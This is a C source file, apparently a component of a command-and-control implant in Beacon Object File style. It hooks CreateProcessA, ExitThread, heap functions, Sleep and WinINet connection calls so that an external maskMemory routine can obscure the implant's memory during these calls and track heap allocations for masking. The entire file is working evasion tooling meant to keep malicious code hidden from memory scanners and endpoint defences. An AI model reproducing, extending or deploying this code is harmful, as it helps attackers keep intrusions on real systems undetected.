#include <windows.h>
#include <wininet.h>

DECLSPEC_IMPORT BOOL      WINAPI KERNEL32$CreateProcessA( LPCSTR, LPSTR, LPSECURITY_ATTRIBUTES, LPSECURITY_ATTRIBUTES, BOOL, DWORD, LPVOID, LPCSTR, LPSTARTUPINFOA, LPPROCESS_INFORMATION );
DECLSPEC_IMPORT VOID      WINAPI KERNEL32$ExitThread( DWORD );
DECLSPEC_IMPORT LPVOID    WINAPI KERNEL32$HeapAlloc( HANDLE, DWORD, SIZE_T );
DECLSPEC_IMPORT LPVOID    WINAPI KERNEL32$HeapReAlloc( HANDLE, DWORD, LPVOID, SIZE_T );
DECLSPEC_IMPORT BOOL      WINAPI KERNEL32$HeapFree( HANDLE, DWORD, LPVOID );
DECLSPEC_IMPORT VOID      WINAPI KERNEL32$Sleep( DWORD );
DECLSPEC_IMPORT HINTERNET WINAPI WININET$InternetConnectA( HINTERNET, LPCSTR, INTERNET_PORT, LPCSTR, LPCSTR, DWORD, DWORD, DWORD_PTR );
DECLSPEC_IMPORT HINTERNET WINAPI WININET$InternetOpenA( LPCSTR, DWORD, LPCSTR, LPCSTR, DWORD );

DECLSPEC_IMPORT size_t WINAPIV MSVCRT$strlen( LPCSTR );
DECLSPEC_IMPORT void*  WINAPIV MSVCRT$malloc( size_t );
DECLSPEC_IMPORT void   WINAPIV MSVCRT$free( void * );

#define memcpy(dst, src, len) __movsb(( u_char* )( dst ), ( u_char* )( src ), len );
#define memset(dst, src, len) __stosb(( u_char* )( dst ), src, len );

extern void maskMemory( BOOL );
extern void addHeapRecord( PVOID, SIZE_T );
extern void updateHeapRecord( PVOID, PVOID, SIZE_T );
extern void removeHeapRecord( PVOID );

LPSTR duplicateString( LPCSTR src )
{
    if ( src == NULL )
        return NULL;

    size_t len = MSVCRT$strlen( src );
    LPSTR copy = ( LPSTR )( MSVCRT$malloc( len + 1 ));

    memcpy( copy, src, len + 1 );
    return copy;
}

BOOL WINAPI _CreateProcessA_Mask( LPCSTR lpApplicationName, LPSTR lpCommandLine, LPSECURITY_ATTRIBUTES lpProcessAttributes, LPSECURITY_ATTRIBUTES lpThreadAttributes, BOOL bInheritHandles, DWORD dwCreationFlags, LPVOID lpEnvironment, LPCSTR lpCurrentDirectory, LPSTARTUPINFOA lpStartupInfo, LPPROCESS_INFORMATION lpProcessInformation )
{
    /* copy pointer args */
    LPSTR lpApplicationNameDup  = duplicateString( lpApplicationName );
    LPSTR lpCommandLineDup      = duplicateString( lpCommandLine );
    LPSTR lpCurrentDirectoryDup = duplicateString( lpCurrentDirectory );
    
    SECURITY_ATTRIBUTES processAttributes;
    memset( &processAttributes, 0, sizeof( SECURITY_ATTRIBUTES ));

    if ( lpProcessAttributes ) {
        memcpy( &processAttributes, lpProcessAttributes, sizeof( SECURITY_ATTRIBUTES ));
    }

    SECURITY_ATTRIBUTES threadAttributes;
    memset( &threadAttributes, 0, sizeof( SECURITY_ATTRIBUTES ));

    if ( lpThreadAttributes ) {
        memcpy( &threadAttributes, lpThreadAttributes, sizeof( SECURITY_ATTRIBUTES ));
    }

    STARTUPINFOA startupInfo;
    memcpy( &startupInfo, lpStartupInfo, sizeof( STARTUPINFOA ));

    PROCESS_INFORMATION processInformation;
    memset( &processInformation, 0, sizeof( PROCESS_INFORMATION ));

    /* mask the memory */
    maskMemory( TRUE );

    /* make the api call */
    BOOL result = KERNEL32$CreateProcessA( lpApplicationNameDup, lpCommandLineDup, &processAttributes, &threadAttributes, bInheritHandles, dwCreationFlags, lpEnvironment, lpCurrentDirectoryDup, &startupInfo, &processInformation );
    
    /* free copied args */
    if ( lpApplicationNameDup )  { MSVCRT$free( lpApplicationNameDup );  }
    if ( lpCommandLineDup )      { MSVCRT$free( lpCommandLineDup );      }
    if ( lpCurrentDirectoryDup ) { MSVCRT$free( lpCurrentDirectoryDup ); }
    
    /* unmask memory */
    maskMemory( FALSE );

    /* copy process info */
    memcpy( lpProcessInformation, &processInformation, sizeof( PROCESS_INFORMATION ));

    /* return api result */
    return result;
}

VOID WINAPI _ExitThread_Mask( DWORD dwExitCode )
{
    /**
     * we mask memory here in case
     * the cleanup code doesn't work
     */
    maskMemory( TRUE );
    KERNEL32$ExitThread( dwExitCode );
}

LPVOID WINAPI _HeapAlloc_Mask( HANDLE hHeap, DWORD dwFlags, SIZE_T dwBytes )
{
    LPVOID ptr = KERNEL32$HeapAlloc( hHeap, dwFlags, dwBytes );

    if ( ptr != NULL ) {
        addHeapRecord( ptr, dwBytes );
    }

    return ptr;
}

LPVOID WINAPI _HeapReAlloc_Mask( HANDLE hHeap, DWORD dwFlags, LPVOID lpMem, SIZE_T dwBytes )
{
    LPVOID new_ptr = KERNEL32$HeapReAlloc( hHeap, dwFlags, lpMem, dwBytes );

    if ( new_ptr != NULL ) {
        updateHeapRecord( lpMem, new_ptr, dwBytes );
    }

    return new_ptr;
}

BOOL WINAPI _HeapFree_Mask( HANDLE hHeap, DWORD dwFlags, LPVOID lpMem )
{
    BOOL result = KERNEL32$HeapFree( hHeap, dwFlags, lpMem );

    if ( result ) {
        removeHeapRecord( lpMem );
    }

    return result;
}

VOID WINAPI _Sleep_Mask( DWORD dwMilliseconds )
{
    maskMemory( TRUE );
    KERNEL32$Sleep( dwMilliseconds );
    maskMemory( FALSE );
}

HINTERNET WINAPI _InternetConnectA_Mask( HINTERNET hInternet, LPCSTR lpszServerName, INTERNET_PORT nServerPort, LPCSTR lpszUserName, LPCSTR lpszPassword, DWORD dwService, DWORD dwFlags, DWORD_PTR dwContext )
{
    /* copy pointer args */
    LPSTR server_name = duplicateString( lpszServerName );
    LPSTR user_name   = duplicateString( lpszUserName );
    LPSTR password    = duplicateString( lpszPassword );

    /* mask memory */
    maskMemory( TRUE );

    /* make api call */
    HINTERNET result = WININET$InternetConnectA( hInternet, server_name, nServerPort, user_name, password, dwService, dwFlags, dwContext );
    
    /* free dup'd args */
    if ( server_name ) { MSVCRT$free( server_name ); }
    if ( user_name )   { MSVCRT$free( user_name );   }
    if ( password )    { MSVCRT$free( password );    }

    /* unmask memory */
    maskMemory( FALSE );

    /* return result */
    return result;
}

HINTERNET WINAPI _InternetOpenA_Mask( LPCSTR lpszAgent, DWORD dwAccessType, LPCSTR lpszProxy, LPCSTR lpszProxyBypass, DWORD dwFlags )
{
    /* copy pointer args */
    LPSTR agent  = duplicateString( lpszAgent );
    LPSTR proxy  = duplicateString( lpszProxy );
    LPSTR bypass = duplicateString( lpszProxyBypass );

    /* mask memory */
    maskMemory( TRUE );

    /* make api call */
    HINTERNET result = WININET$InternetOpenA( agent, dwAccessType, proxy, bypass, dwFlags );
    
    /* free dup'd args */
    if ( agent )  { MSVCRT$free( agent );  }
    if ( proxy )  { MSVCRT$free( proxy );  }
    if ( bypass ) { MSVCRT$free( bypass ); }
    
    /* unmask memory */
    maskMemory( FALSE );

    /* return result */
    return result;
}
